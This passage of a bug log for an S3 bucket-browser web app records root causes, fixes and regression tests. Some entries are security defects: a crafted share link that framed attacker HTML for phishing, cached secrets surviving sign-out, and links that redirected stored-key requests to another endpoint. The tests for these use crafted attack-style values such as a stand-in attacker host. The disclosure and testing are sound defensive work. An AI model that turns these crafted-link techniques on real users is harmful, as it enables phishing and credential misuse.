**Why it wasn't caught earlier.** The pre-push hook runs no browser layer: the browser matrix
is CI-only by design (since v1.62.3). This session's and BUCKET-5's local container pairs were scoped to
`E2E_DEVICES=desktop`. A dark-mode contrast spec is device-sensitive, so desktop-only pairs could not
see it. Rule going forward: a spec that measures rendering (contrast, layout, fonts) runs its pair on
the mobile devices too.

**Test case.** The existing `test/e2e/browser/contrast.test.mjs` (dark) on webkit × iPhone 13 / Pixel 5
is the regression test; it now runs in each local pair for rendering specs. Not covered: real iOS
Safari. The harness cannot represent it, so whether the quirk occurs on a real device is unknown.

## BUG-080 — The pre-push hook tagged commits that CI's format gate rejects, so the version got no Release

**Date:** 2026-10-16 · v1.62.2 and v1.64.0 affected · fix in the next release

**Symptom.** v1.64.0's tag pipeline failed `format`; `reproducibility` was skipped and
`release` (which needs it) never ran, so v1.64.0 has a tag but no GitLab Release. v1.62.2
went the same way (2026-09-15, a codemod's unformatted output).

**Root cause (verified).** `.githooks/pre-push` ran `npm run format:check || echo …` — advisory —
then built, tested and created + pushed the version tag. CI's `format` job is blocking and
`release` needs `reproducibility`, which a red test stage skips. The v1.64.0 push log shows the
warning followed by "Tests passed — push proceeding. Tag v1.64.0 created." Contributing (the
agent's own step, not repo code): the "fix" before that push was
`npx --prefix <worktree> prettier --write <abs path>` run from the main checkout. Prettier resolves
`.prettierignore` from the working directory, and the main checkout's ignores `.claude-scratch/`
(line 8), where agent worktrees live, so the file was skipped with "All matched files use Prettier
code style!" and exit 0 (reproduced; with `--ignore-path` the same call reports the file, exit 1).

**Fix.** The hook's format step blocks: `npm run format:check || { echo …; exit 1; }`, before the
build and before the tag. Formatting runs from the package root (`npm run format`), which is
correct in any worktree.

**Why it wasn't caught earlier.** The step was deliberately advisory during the formatter's
bake-in; nothing linked "CI format red" to "no Release" until it happened twice.

**Test case.** `test/source-invariants.test.js` "pre-push hook: formatting blocks the push
(BUG-080)" (fails on the `|| echo` line). Manual repro: an unformatted `test/zz-*.mjs` + a
branch push line on stdin → pre-fix: warning, build, tests, tag (the v1.64.0 push log); fix:
"Formatting is not clean …", exit 1, no build, no tag.

> **Container evidence for BUG-076…079 (v1.64.0).** Image `mcr.microsoft.com/playwright:v1.60.0-noble`
> (chromium-1223, firefox-1522, webkit-2287), desktop lanes; `E2E_FILES` = `keyboard.test.mjs`,
> `contrast.test.mjs`, `issue-49-mobile-actions.test.mjs` (the mobile cases pin their own Pixel 5 /
> 800 px contexts, so the device axis is fixed by the spec). **Pre-fix** (3ab347e + the new specs):
> every engine 12 tests, 3 pass, 9 fail — exactly the 9 new cases. **Fix:** every engine 12/12.
> Component pair (`npm run test:ui`): pre-fix 580 pass / 10 fail (exactly the 10 new cases), fix 590/590.

## BUG-076 — "+ bucket" from the connected sidebar left the view broken

**Date:** 2026-10-16 · REPORT C7 (BUCKET-1 lane 07 F8) · v1.64.0

**Symptom.** While connected, ☰ → "+ bucket" cleared the bucket and secret but stayed
connected: the file list showed a red listing error and the sidebar form still showed the
old bucket. The splash variant of the same control worked.

**Root cause.** `handleAddBucket` (App.jsx) reset `credentials` for a new bucket without
leaving the `connected` session, so the Browser re-listed against an empty bucket.

**Fix (v1.64.0).** From the connected view, "+ bucket" now does what switching to a bucket
without a cached secret does: closes the sidebar and returns to the connect form, pre-filled
with the account and with the account's secret if this tab holds it. Scope: App.jsx only.

**Why it wasn't caught earlier.** The Slice 3 tests exercised "+ bucket" on the splash only.

**Test case.** `test/components/app.test.jsx` '"+ bucket" while connected opens the
new-bucket form for that account' (pre-fix: fails on "the connected view is left").

## BUG-077 — Phone selection bar ran off-screen and froze the page; mid-width rows lost their actions

**Date:** 2026-10-16 · REPORT M1, M2, P1 (lanes 02, 08) · v1.64.0

**Symptom.** On a ~390 px phone, after selecting a file the batch bar's Copy/Delete sat at
x≈371–500 — reachable only by an unmarked sideways pan — and the next interaction took
7.8–12.7 s (lane 08, 1,000 rows, throttled). Between 641 and ~975 px a long filename pushed
every row action off-screen.

**Root cause.** `.batch-bar` was `display:flex` without `flex-wrap`; BUG-042's name-wrap rule
applied only at ≤640 px.

**Fix (v1.64.0).** `flex-wrap: wrap` on `.batch-bar`; the name-wrap/actions-wrap rules now
apply at ≤1024 px. Not re-measured: the selection-freeze timing (the overflow that caused it
is gone; lane 08's in-container check showed the same rule bringing it to 0.57 s).

**Why it wasn't caught earlier.** The #49 spec measured row actions only, never the batch bar,
and only at Pixel 5 width.

**Test case.** `test/e2e/browser/issue-49-mobile-actions.test.mjs` "batch bar actions are
reachable after selecting a row" (pre-fix: "Copy 1" at x=371 on 393 px) and "row actions sit
inside an 800 px viewport next to a long filename" (pre-fix: a button at x≈1090).

## BUG-078 — Keyboard users could not browse; dialogs were not dialogs

**Date:** 2026-10-16 · REPORT K1–K3, Codex R07 · v1.64.0

**Symptom.** Opening a folder, going up a level, previewing a file, sorting and picking a
saved bucket were click-only; a 70-stop Tab walk reached none of them. Modals took no focus,
had no role, did not trap Tab or return focus, and only 4 of 13 closed on Escape. The closed
sidebar kept 22 invisible Tab stops (the very first Tab landed in it).

**Root cause.** `<span onClick>` / `<tr onClick>` / `<th onClick>` everywhere; `Modal.jsx` was a
bare overlay; the sidebar was only `translateX(-100%)`.

**Fix (v1.64.0).** Crumbs, sort headers (button inside the `th`, `aria-sort`) and saved-bucket
names are `<button>`s; folder and file names in the draggable rows are `role="button"`
spans with Enter/Space (Firefox will not start a drag from a `<button>`). `Modal` gets
`role="dialog"`, `aria-modal`, `aria-labelledby` its `.modal-title`, initial focus, a Tab
trap, Escape (stopped so it does not also close the sidebar) and focus return — one change
covering all 12 modals. The closed sidebar is `inert`.

**Why it wasn't caught earlier.** No spec ever drove the app without a mouse.

**Test case.** `test/e2e/browser/keyboard.test.mjs` (4 cases: folder/crumb, preview + focus
return, sort, sidebar Tab stops); `test/components/modal.test.jsx`, `browser-internals.test.jsx`,
`accounts-manager.test.jsx`, `app.test.jsx` (inert).

## BUG-079 — Accent text and primary buttons failed contrast (2.98:1 light, 2.38:1 dark)

**Date:** 2026-10-16 · REPORT A1, A2 (lanes 01, 03) · v1.64.0

**Symptom.** White text on Connect and every primary button, and every file/folder name,
crumb and active sort header, used `#1aa3c0` (2.98:1; dark `#22b8cf` 2.38:1; AA is 4.5:1).
Warn and success text also failed. In dark mode a selected row became a near-white band.

**Root cause.** The palette predates any contrast check; selected rows and on-accent text
were literals (`#e8f4fd`, `#fff`).

**Fix (v1.64.0).** `--accent` is look B's primary (`#0b6e85` light, `#4fc3e0` dark), with a new
`--on-accent` (white / `#0e0f12`); success/warn text darkened; selected rows tint from the
accent; `color-scheme` set per theme. All pairs ≥ 4.95:1 (scratch calculation, then measured
rendered in the spec).

**Why it wasn't caught earlier.** No review measured contrast until BUCKET-1.

**Test case.** `test/e2e/browser/contrast.test.mjs` (rendered text vs effective background,
light and dark; pre-fix: 2.98:1 / 2.38:1 on Connect).

---

## BUG-075 — Distinct object keys could share one path inside a downloaded ZIP

**Date:** 2026-10-16 · GitLab #79 · v1.63.5

**Symptom.** Keys that sanitize to the same archive path — `a:b.txt`/`a?b.txt` → `a_b.txt`,
`trail.txt`/`trail.txt.`, NFC/NFD `café.txt`, `p/q`/`p//q` — became duplicate entries. Readers
addressing by name saw one; `unzip -o` extracted 4 files from 8 entries, silently dropping
the rest. Found by the Codex review (R06), reproduced with an independent reader and
extractor by BUCKET-1 lane 09.

**Root cause.** `zipEntryPath` maps each key independently; neither engine (in-place
`computeZipLayout`, serial `runSerialZipJob`) had a job-wide uniqueness step.

**Fix (v1.63.5).** `allocateZipPaths(keys, prefix)` (zip-naming.js) assigns one path per key,
processing keys in sorted order: a path already taken, compared NFC + case-insensitively
(macOS/Windows extract `A.txt` and `a.txt` onto one file), or equal to a folder elsewhere in
the archive gets the move code's " (n)" suffix (`freeFileKey`). Folders are never renamed.
Both engines use it over the job's full non-SKIPPED key set, so a resume and the in-place →
serial fallback assign identical paths. Behaviour change: a bucket holding case-only
variants now gets a suffixed second name in its ZIPs. Not addressed: path-length truncation
limits of extractors.

**Why it wasn't caught earlier.** ZIP fixtures used ordinary names; sanitization was tested
per key, never across a job.

**Test case.** `test/e2e/browser/download-zip.test.mjs` "distinct keys that sanitize to one
name still get distinct entries (#79)" (8 colliding keys: 8 entries, 8 case-insensitively
distinct names, every body present; read with `test/helpers/zip-reader.js`);
`test/zip-job-run.test.js` test 13 (serial engine, interrupted then resumed);
`test/zip-layout.test.js` allocateZipPaths cases (suffixing, file-vs-folder, case, order
independence). Matched pair: see "Container evidence".

---

## BUG-074 — "Clear all app data" left downloaded object bytes and object names behind

**Date:** 2026-10-16 · GitLab #78 · v1.63.5

**Symptom.** After "Yes, clear everything" and the reload, OPFS still held
`bucketer-zip-*.zip` staging files (real downloaded object bytes; completed ZIP downloads keep
theirs too) and localStorage still held `bucketer:mtime:<bucket>:<key>:<ts>` entries (bucket
and object names). With the job records gone, the staged bytes were orphaned with no UI path
to remove them. Found by the Codex review (R05), reproduced in Chromium with a real UI ZIP
download by BUCKET-1 lane 09.

**Root cause.** `wipeAllAppData` removed an enumerated list of `s3b_*` keys; the mtime cache
lives outside that namespace. Nothing in the wipe touched OPFS; the startup sweep only
removes aged `bucketer-tmp-*` files.

**Fix (v1.63.5).** `wipeAllAppData` also removes every `bucketer:mtime:` key (by prefix). The
wipe action then calls `wipeAppOpfsFiles(root)` (zip-prefetch.js), which removes every
`bucketer-zip-*` and `bucketer-tmp-*` OPFS file regardless of age, best-effort per entry. Other
features' storage on the origin is untouched. The dialog's list now names both stores. Not
addressed: a second tab blocking `deleteDatabase` (still resolves on `onblocked`), completed
ZIP downloads keeping staging until cleared, staged-byte usage in Storage & Privacy.

**Why it wasn't caught earlier.** The wipe had unit tests per enumerated key; no test seeded
a store outside the enumeration, and no browser test ran the wipe.

**Test case.** `test/e2e/browser/storage-wipe.test.mjs` (seeds OPFS staging/temp/foreign
files and mtime/s3b_/foreign keys, runs the real UI wipe, checks after reload: app files and
keys gone, foreign ones kept); `test/storage.test.js` "wipeAllAppData clears the file-mtime
cache (#78)"; `test/zip-prefetch.test.js` wipeAppOpfsFiles cases. Harness fidelity: WebKit
exposes no OPFS in this harness, so its lane covers the localStorage half only. Matched pair:
see "Container evidence".

**Container evidence (BUG-074, 075).** Image `mcr.microsoft.com/playwright:v1.60.0-noble` (Chromium 148.0.7778.96, Firefox 150.0.2, WebKit 26.4), desktop lanes, pre-fix tree = origin/main 6a5514d + these specs. **#79** (`download-zip.test.mjs`, 6 tests/lane): pre-fix the new arm FAILS on chromium and firefox (names `a_b.txt`, `café.txt`, `trail.txt` each twice), post-fix 5 pass + 1 skip there; WebKit has no ZIP button (arm skipped by design). **#78** (`storage-wipe.test.mjs`): pre-fix FAIL on all three (`mtime keys must be gone`), post-fix PASS on all three. The pre-fix run stops at the mtime assertion, so the OPFS half's fail-before evidence is a host-Chromium run with only the mtime half fixed: `only the foreign OPFS file survives` FAILED with `bucketer-tmp-p0` and `bucketer-zip-review-fixture.zip` still present. **Re-run after rebasing onto v1.63.4 (6b071e2)**, same image, both specs in one run: pre-fix tree = 6b071e2 + these specs → chromium 3 pass / 2 fail / 1 skip, firefox 3/2/1, webkit 1/1/4 (the same assertions as above); fixed tree → chromium 5/0/1, firefox 5/0/1, webkit 2/0/4. Mobile lanes not run (device-invariant); CI runs the 3×3.

---

## BUG-073 — A crafted `#dl=` link framed attacker HTML inside Bucketer's download page

**Date:** 2026-10-16 · GitLab #77 · v1.63.4

**Symptom.** A `#dl=` share link whose URL ended in `.pdf` made the download page embed that
URL in `<iframe sandbox="allow-scripts">`. The URL is chosen by whoever builds the link, so an
attacker could serve HTML under a `.pdf` name and show a "session expired — re-enter your
credentials" form, with working script, under the real Bucketer host in the address bar
(the frame could not read Bucketer's storage; the risk is phishing). Found by the BUCKET-1
deep-dive security lane (2026-10-16, S2), demonstrated in Chromium.

**Root cause.** `DownloadPage` passed every previewable kind to `PreviewMedia`, whose PDF
branch allows scripts for Firefox's pdf.js (#46). That is safe only for URLs Bucketer itself
presigned with `ResponseContentType: application/pdf` (the in-app preview); `share-url.js`
checks only the `https://` prefix of a `#dl=` URL.

**Fix (v1.63.4).** `DownloadPage` no longer previews PDFs: they are offered through the
Download link only. Image/audio/video/text previews are unchanged (none can run script). The
in-app PDF preview is untouched.

**Why it wasn't caught earlier.** Every `#dl=` test used a genuine presigned URL; the
sandbox comment reasoned about the in-app URL only, and the v1.14.0 review rated the frame
when it was `sandbox=""`.

**Test case.** `test/components/download-page.test.jsx` "a .pdf link is offered for download
only, never framed (#77, S2)"; `test/e2e/browser/pdf-preview.test.mjs` "#dl= page does not
frame the link's PDF (#77)" (route-served HTML at `attacker.example.test/statement.pdf`:
Download link present, no iframe, no document request for the URL), next to the BUG #46
in-app PDF iframe test. Matched pair: see "Container evidence" below.

---

## BUG-072 — Sign out left other connections' secrets cached; the next user could switch into them

**Date:** 2026-10-16 · GitLab #76 · v1.63.4

**Symptom.** After person A signed out on a shared machine, person B could connect with any
key, click A's saved bucket in the header tab strip or sidebar, and be connected as A with no
secret prompt, until the tab was reloaded. Storage & Privacy meanwhile showed the secret as
"Not stored". Found by the BUCKET-1 deep-dive security lane (S1), demonstrated in Chromium.

**Root cause.** Every connect caches the secret in the in-memory quick-switch cache
(`secret-cache.js`); `switchToConnection` connects whenever that cache has the credential's
fingerprint. `handleDisconnect` (the Sign out button) cleared sessionStorage only;
`clearSecretCache` and `forgetCachedSecret` had no callers. Deleting a saved connection did
not forget its secret either.

**Fix (v1.63.4).** `handleDisconnect` calls `clearSecretCache()`. `handleDeleteProfile`
forgets the deleted connection's credential fingerprint unless another saved connection still
uses it. Running transfers are not cancelled (their clients already hold the credentials);
whether Sign out should also end background work is an open product question (Codex R12).

**Why it wasn't caught earlier.** The cache was reviewed for at-rest risk ("zero new at-rest
risk") and that holds; nobody tested sign-out followed by a second person in the same tab.

**Test case.** `test/e2e/browser/profiles.test.mjs` "#76 — Sign out forgets cached secrets"
(after A signs out and B connects, clicking A's bucket shows the connect form with an empty
secret and no request is signed with A's key ID); `test/components/app.test.jsx` "deleting a
saved connection forgets its cached secret (#76)". Matched pair: see "Container evidence".

---

## BUG-071 — A move deleted a source that was replaced between the copy and the delete

**Date:** 2026-10-16 · GitLab #75 · v1.63.4

**Symptom.** If another writer replaced a source object after Bucketer's server-side copy
and before its delete, the move deleted the replacement and reported success; the
destination held only the earlier bytes. Found by the Codex review (R04) and reproduced
against the stateful mock S3 by BUCKET-1 lane 09.

**Root cause.** Copy and delete were addressed by key only; nothing tied the deleted object
to the one that was copied (no ETag/version check, no conditional headers).

**Fix (v1.63.4).** For move and folder rename, `move-queue.js` reads the source ETag before
the copy and again immediately before the delete; a changed source is kept and reported
("The source changed while it was being moved, so it was kept…"). Provider-neutral (HEAD
only), so it narrows the race rather than closing it: a write between the final HEAD and the
DELETE is still not caught. Conditional copy/delete headers (#35) would close it where a
provider supports them. Not addressed: the destination-side race (a writer creating the
destination after the collision scan), and a resumed multipart copy whose source changed
between sessions (parts from two versions).

**Why it wasn't caught earlier.** Move tests use a single writer; no test injected a
concurrent change between the copy and the delete.

**Test case.** `test/e2e/node/move-identity.test.mjs` "#75" (a hooked real client PUTs new
source bytes right after `CopyObject` returns; asserts the source still holds the
replacement, the destination the original, `moved: 0`, one error). Matched pair (node layer,
host): pre-fix FAIL "the replacement must survive", post-fix PASS. Harness fidelity: the mock
returns real MD5 ETags on HEAD/Copy/Complete; providers that omit ETags get no protection
(and no regression). Not verified against real providers.

---

## BUG-070 — Move resume deleted the source when an unrelated object sat at the destination

**Date:** 2026-10-16 · GitLab #74 · v1.63.4

**Symptom.** Resuming an interrupted move treated "the destination key exists" as proof the
copy had finished and deleted the source. If anything else had created that key meanwhile,
the original was lost and the move reported success. Found by the Codex review (R02),
reproduced against the stateful mock S3 by BUCKET-1 lane 09.

**Root cause.** `resumeMoveOperation` split items on `existing.has(it.destKey)` and deleted
every "already" source unconditionally; the persisted record had no evidence of which copy
it had written.

**Fix (v1.63.4).** After each successful copy the job record now stores
`copied[sourceKey] = { srcEtag, destEtag }` (the destination ETag returned by the copy
itself; `copyObjectMultipart` now returns the Complete ETag), persisted before the source
delete. Resume finishes an existing-destination item only if that proof exists, the
destination's current ETag matches it, and the source is unchanged; otherwise the item is
reported ("An object already exists at the destination that this move can't confirm it
wrote, so the source was kept") and the source kept. Pending items on resume follow the same
copy → proof → guarded-delete path. Records written before this fix carry no proof and are
treated conservatively (their existing destinations are reported, sources kept). A crash
between a copy and its proof being persisted also lands in the conservative case.

**Why it wasn't caught earlier.** The resume unit test "skips an item already at the
destination and deletes its lingering source" pinned the unsafe rule as intended behaviour;
no test placed a foreign object at the destination.

**Test case.** `test/e2e/node/move-identity.test.mjs` "#74" (real interrupted move, foreign
destination written before resume: source bytes survive) and "#74 (positive)" (a genuine
copied-but-not-deleted item is still finished). `test/move-resume.test.js`: the old test now
requires proof; new cases for no proof and a replaced destination. Matched pair (node layer,
host): pre-fix FAIL "the source must survive", post-fix PASS.

---

## BUG-069 — Inline rename overwrote an existing file that was not on the loaded listing page

**Date:** 2026-10-16 · GitLab #73 · v1.63.4

**Symptom.** Renaming a file to a name that existed in the bucket but was not among the
loaded listing rows (a later page, or created since listing) copied over that object and
deleted the source, with no error. Any folder larger than one page could trigger it.
Contradicts README "Bucketer never overwrites". Found by the Codex review (R03), reproduced
by BUCKET-1 lane 09.

**Root cause.** `useRename.commitRename` checked collisions with
`items.some((o) => o.Key === newKey)`; `items` holds only loaded pages. The copy that followed
was unconditional.

**Fix (v1.63.4).** Before copying, `commitRename` HEADs the target key: it proceeds only on a
definite 404; an existing object is refused with "A file with that name already exists.", and
any other HEAD failure refuses with its message rather than risking an overwrite. A writer
racing between the HEAD and the copy is not closed (#75 / #35). The single-request-copy
limit for files over 5 GB (also in R03) is unchanged.

**Why it wasn't caught earlier.** The component test titled "renaming to an existing file
name shows an error and does not copy" actually tested the `a/b` slash rejection, so the
collision path had no test, and listings in tests fit on one page.

**Test case.** `test/components/browser-file-rename.test.jsx` "renaming onto an existing key
that is not on the loaded page is refused (#73, R03)" (mis-titled test renamed);
`test/e2e/browser/file-rename.test.mjs` (`s3b_max_keys=2`, rename `a.txt`→`z.txt` where z is
on page 2: both objects keep their bytes, refusal shown), next to the BUG-062 normal rename.
Matched pair: see "Container evidence".

---

## BUG-068 — Dropped uploads went to the previously connected bucket after switching buckets

**Date:** 2026-10-16 · GitLab #72 · v1.63.4

**Symptom.** After switching from bucket A to bucket B (sidebar reconnect or saved-bucket
quick-switch), a file dragged onto the browser was uploaded to A while the screen showed B
and the queue reported "Done"; a same-named object in A was overwritten. Retrying an A
upload after the switch went to B. The file picker was unaffected. Found by the Codex review
(R01), reproduced in Chromium by BUCKET-1 lane 09.

**Root cause.** The BUG-031 class again: `UploadQueue` exposes `addFiles` once via `onMount`
(`[]` deps) and stays mounted across connected-to-connected switches, so drops ran the
mount-time closure over `client`/`bucket`/`provider`/`credentials`. BUG-031 made only the
destination prefix live. Per-item actions (Retry/Restart, Resume, Cancel) read the
*current* connection instead of the item's.

**Fix (v1.63.4).** `UploadQueue` keeps a live `originRef` ({client, bucket, provider,
credentials}); `addFiles` stamps it on each new item, and every per-item path (upload,
multipart, retry, resume, cancel, batch cancel) uses `item.origin`. A switch therefore
neither sends new drops to the old bucket nor retargets existing items. Not changed: an A
completion still calls `onCapabilityChange`/`onUploadsComplete` for whatever is on screen,
and the log entry is written with A's origin as before.

**Why it wasn't caught earlier.** BUG-031's fix and spec covered the folder half only; no
test switched connections before dropping.

**Test case.** `test/components/upload-queue-origin.test.jsx` (drop routed through the
onMount `addFiles` after an A→B rerender goes to client B / `bucket-b`; Retry of a failed A
item after the switch goes to A); `test/e2e/browser/issue-2-drop-destination.test.mjs` "#72"
(sidebar reconnect and saved-bucket quick-switch, then drop: the bytes are in B, nothing in
A), next to the BUG-031 folder case. Matched pair: see "Container evidence".

**Container evidence (BUG-068, 069, 072, 073).** Image `mcr.microsoft.com/playwright:v1.60.0-noble` (Chromium 148.0.7778.96, Firefox 150.0.2, WebKit 26.4), desktop lanes, `E2E_FILES` = issue-2-drop-destination, file-rename, profiles, pdf-preview (16 tests per lane). Pre-fix (origin/main 6a5514d + these specs): 11 pass / 5 fail on each of chromium, firefox and webkit — exactly the five new cases (`must NOT land in bucket-a` ×2, `the existing z.txt is not overwritten`, `no request may be signed with A's key`, `no frame on the download page`). Post-fix: 16/16 on all three. Mobile lanes not run (the fixes are device-invariant); CI runs the full 3×3. BUG-070/071 are node-layer only (host Node 22).

---

## BUG-067 — A pasted or stale share link auto-connected the stored key to the link's endpoint

**Date:** 2026-09-16 · GitLab #70 · v1.63.1

**Symptom.** A tab that still held a secret (sessionStorage) and was then loaded, as a full
navigation, with a share link naming a different endpoint/bucket/base folder connected with
no click — the stored key's SigV4 requests went to whatever host the link named, and
`saveCredentials` persisted the link's values as the last-connected connection. The benign
variant: after a bucket quick-switch the hash still carried the previous link's connection
params, so a reload connected the new record's key to the old link's target (at best a
confusing 403). A link-supplied base folder also silently rewrote the stored floor; the
pre-fill banner never mentioned it. Found by the security lane of the prefix-access design
panel (`docs/review-prefix-access/30-security.md` F1/F3), verified by code reading; the
browser path is now covered by the fix's spec.

**Root cause.** The mount effect built `merged = { ...base, ...fromUrl }` and called
`handleConnect(merged)` whenever endpoint/bucket/keyId/secret were all present — the
presence of a secret was treated as consent to connect to whatever the URL said.

**Fix (v1.63.1).** `urlChangesConnection(fromUrl, stored)` (url-params.js) compares only
the fields the link set (endpoint sans trailing slash, bucket, keyId, provider, region,
normalized basePrefix). When the link changes the connection, the mount effect skips
auto-connect and pre-fills the form with the secret cleared; the banner enumerates what the
link set via `describeUrlParams` ("Pre-filled from the link: endpoint, bucket, base folder
team/ — …"). A link that merely repeats the stored connection still reloads.

**Why it wasn't caught earlier.** Every share-link e2e opened the link in a fresh context
with no stored secret, so the merge-and-connect path only ever ran the legitimate
"reload my link" case; nobody modelled a secret-holding tab receiving a different link.

**Test case.** `test/e2e/browser/profiles.test.mjs` "#70 — a link that changes the
connection does not auto-connect": a connected tab navigated to
`?x#endpoint=<a second mock>&bucket=evil-bucket` shows the form with the link's values, an
empty secret and the banner naming "endpoint, bucket", mounts no file-input, and the
second mock's request log stays empty; the control case still auto-connects. Unit table in
`test/url-params.test.js` (equal / trailing slash / unnormalized floor / differing /
newly-set floor). Matched pair in the container: recorded below in "Container evidence".

---

## BUG-066 — The navigation prefix in a link was read raw: "New folder" could write a sibling key

**Date:** 2026-09-16 · GitLab #68 · v1.62.7

**Symptom.** A link written as `#prefix=clients/acme` (no trailing slash) listed every key
that merely starts with `clients/acme` (`clients/acme-old/`, `clients/acme.txt`) under a
breadcrumb claiming the folder, and **New folder → Reports** PUT the sibling key
`clients/acmeReports/`. `../`, backslashes and >1024-character values passed straight
through. Demonstrated at unit level by the security lane (`30-security.md` F2).

**Root cause.** Three Browser sites read `prefix` from the hash / history state and only
`startsWith`-clamped it to the floor; `readUrlParams` deliberately never touched `prefix`,
so the validation every connection param gets (and the Base folder gets) never applied, and
`useNewFolder` composes `prefix + name + '/'` with no slash repair.

**Fix (v1.62.7).** `sanitizeNavPrefix()` (base-prefix.js) applies the Base-folder rule and
normalizes to the prefix contract; `readHashPrefix()` (url-params.js) is the one hash read;
all three Browser sites use them before `clampToFloor`. `region` gets the keyId guard.

**Why it wasn't caught earlier.** Every deep-link spec used contract-shaped prefixes ending
in `/`; the reader's contract ("non-empty ⇒ ends in /") was assumed at the read site rather
than enforced there.

**Test case.** `test/e2e/browser/prefix-scope.test.mjs` "a slash-less deep-link prefix is
normalized, so New folder creates a child, not a sibling" (mock log: the listing asks for
`…/sub/`, never the bare string; the PUT lands at `…/sub/Reports/`). Unit tables in
`test/base-prefix.test.js` and `test/url-params.test.js`; component cases in
`test/components/browser-base-prefix.test.jsx` (slash-less normalized before the first
listing; traversal rejected to the floor).

---

## BUG-065 — A Base folder set on recovery never reached the saved connection (quick-switch looped)

**Date:** 2026-09-16 · GitLab #67 · v1.62.6

**Symptom.** A saved connection with an empty Base folder fails on a prefix-restricted key;
the user sets the Base folder on the failed screen and connects successfully; a later
quick-switch tab click (or sidebar select) back to that connection fails again with the
field reverted to empty and one denied root ListObjectsV2 reaching the provider. Reproduced
live by the QA lane (`docs/review-prefix-access/40-qa-plan.md`): a same-tab reload happened
to work, which is why the loop went unnoticed.

**Root cause.** `saveConnectionRecord` was only called from the explicit Save action and
the gated-off vault-offer path; a plain connect persisted the floor only to the flat
last-connected mirror. Quick-switch re-resolves the record, whose floor was still `''`.
`handleConnect` also rewrote the flat mirror on failure, so one failed switch clobbered the
recovered reload path too.

**Fix (v1.62.6).** On the `list → permitted` capability transition (a listing at the floor
succeeded), if a saved connection is selected and its record's floor is empty while the live
floor is set, write that one field (partial update), refresh the sidebar, toast "Base folder
saved to <name>". `discoveredFloor()` never overrides a stored floor.

**Why it wasn't caught earlier.** The prefix-scoped-key specs either connected with the
Base folder already set or asserted the recovery hint; none recovered and then switched.
The reload path masked the record-side gap.

**Test case.** `test/e2e/browser/prefix-scope.test.mjs` "a Base folder set on recovery is
saved to the connection, so quick-switch no longer loops" — the saved record itself carries
the floor, and the switch renders a row from inside the floor with no root list; a
reload-based check is deliberately not the measure. Unit: `discoveredFloor` table.

---

## BUG-064 — Diagnostics blamed CORS with certainty when a folder-limited key was equally likely

**Date:** 2026-09-16 · GitLab #66 · v1.62.5

**Symptom.** On the connect screen with no Base folder, when the provider's denial reached
the browser without CORS headers ("Failed to fetch"), **Run diagnostics** returned five
green ticks and, in bold, "almost certainly missing or incorrect CORS configuration" — a
confident wrong answer for a key merely restricted to a folder. Reproduced by the UX lane by
aborting only the list request at the network layer.

**Root cause.** `runDiagnostics`' all-probes-pass branch had one verdict for the connect
screen (`cors-blocked`); the 2026-07-26 inference ("correctly configured CORS would surface
even bad credentials as a readable 403") holds only when the provider sends CORS headers on
error responses, which is exactly the case the connect screen cannot know.

**Fix (v1.62.5).** `diagnosticsProps` carries `basePrefixUnset`; `!connected &&
basePrefixUnset` with all probes passing yields `cors-blocked-or-scoped`, whose text names
both causes and never says "almost certainly"; every other context keeps its verdict.
ErrorBlock renders that verdict without emphasis. Mock knob `corsOnErrors:false`.

**Why it wasn't caught earlier.** The mock attached CORS headers to every response, so the
masked shape could not occur in the harness and no spec ever clicked Run diagnostics.

**Test case.** `test/e2e/browser/prefix-scope.test.mjs` "a CORS-masked denial with no Base
folder still offers Set base folder, and diagnostics name both causes" (MinIO override so no
engine depends on `*.localhost` resolution). Unit: verdict selection table in
`test/connection-diagnostics.test.js`; mock self-tests in `test/e2e/mock-s3/server.test.mjs`.
Harness fidelity: `corsOnErrors:false` models the hypothesis that a provider omits CORS
headers on errors; it does not establish that Backblaze B2 does.

---

## BUG-063 — The failed-connect explanation for a prefix-restricted key was never seen

**Date:** 2026-09-16 · GitLab #65 · v1.62.4

**Symptom.** Reported by the operator on Backblaze B2: "when an application key is limited
to accessing a prefix, login fails without any explanation or reason why." On v1.62.3 the
explanation existed — but after the denied first listing the error block rendered at
top≈914px in a 720px desktop viewport and top≈931px in a 727px Pixel 5 viewport, `scrollY`
stayed 0 and focus stayed on `<body>`; the only visible change was the header pill turning
to "Failed". Measured by the UX lane and re-measured by the EM
(`.claude-scratch/prefix-access/verify-offscreen.mjs`). On the CORS-masked shape the
folder-restriction cause was the last sentence of the CORS paragraph.

**Root cause.** No scroll-into-view or focus on the `session='failed'` transition; the
scope hint was a third red paragraph with no action; the field it named sat a whole form
above; the generic guidance told the user to check CORS after a parsed 403. The 2026-08-13
design declined a focus-jump with "reconsider if users miss it".

**Fix (v1.62.4).** ErrorBlock `focusOnMount` (scroll + focus, tabIndex -1) on every new
error; the scope hint is a first-class block before any CORS note on both wire shapes, with
an inline **Set base folder** button that scrolls to and focuses `#cred-baseprefix`;
set-but-denied variant; `SignatureDoesNotMatch`/`InvalidAccessKeyId` suppress the hint;
generic CORS guidance dropped on a parsed permission response; a failed quick-switch titles
the error "Couldn't open <bucket>"; stale "probe in flight" header comment corrected.

**Why it wasn't caught earlier.** The existing spec asserted
`textContent.includes('Base folder')`, which passes for text nobody can see — a proxy, not
an observable (the 2026-07-31 postmortem class). Full-page screenshots in the design brief
hid it too; only viewport capture showed it.

**Test case.** `test/e2e/browser/prefix-scope.test.mjs` "connecting WITHOUT a Base folder:
the denial is seen, focused, and Set base folder lands in the field" (+ Pixel 5): geometry
(`getBoundingClientRect` inside `innerHeight`) and `document.activeElement`, then the field
focused and in view after the click; "a SignatureDoesNotMatch denial gets no Base folder
hint"; "switching to a saved bucket the key cannot list titles the error with that bucket".
Component: `test/components/error-block.test.jsx` (#65 cases). Post-fix geometry on host
chromium: desktop top 225 / Pixel 5 top 199, focused.

**Container evidence (BUG-063…067, shared spec runs; image
`mcr.microsoft.com/playwright:v1.60.0-noble`, podman, all three engines × desktop / Pixel 5 /
iPhone 13).** Baseline on untouched `origin/main` @ 0b24aea: node layer 64/64; nine browser
lanes 66 tests each, 0 failures (skips 1–4 per lane, device-gated). **Pre-fix (FAIL):** the
final `prefix-scope.test.mjs` + `profiles.test.mjs` run against `origin/main` source (plus the
new specs, mock knob and runner filter) — every lane 22 tests, 11 pass / 11 fail; the eleven
failures are exactly the new cases (E1 ×3 incl. the bad-credential negative, E2, quick-switch
title, E3 loop, S1, L1 ×2, S2 ×2) and every pre-existing case passes. **Post-fix (PASS):**
the same two specs against the fixed source (c48c7d9) — every lane 22 tests, 22 pass, 0
fail (chromium, firefox, webkit × desktop, Pixel 5, iPhone 13). The full post-change matrix
